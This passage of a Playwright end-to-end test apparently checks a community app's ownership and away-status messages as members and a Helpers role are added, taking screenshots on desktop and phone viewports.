  await page.getByRole("button", { name: "Community settings" }).click();
  await expect(away).toContainText("and you have one.");
  const dir = process.env.E2E_SHOTS;
  if (dir) await page.screenshot({ path: `${dir}/89-while-away.png` });
  await page.setViewportSize({ width: 390, height: 844 });
  await page.getByRole("button", { name: "Overview" }).click();
  const helpers = role(5, "Helpers", 1 << 8);
  const two = [{ ...bea, roles: [4] }, { ...cem, roles: [5] }];
  await show(page, now(two, [top, helpers, everyone]));
  await expect(away).toContainText("and you have two.");
  if (dir) await page.screenshot({ path: `${dir}/89-phone-while-away.png` });
  await show(page, now([...two, person("04", "Dan", [5])], [top, helpers, everyone]));
  await expect(page.getByText("You own it. To leave")).toBeVisible();
  await expect(away).toHaveCount(0);
});
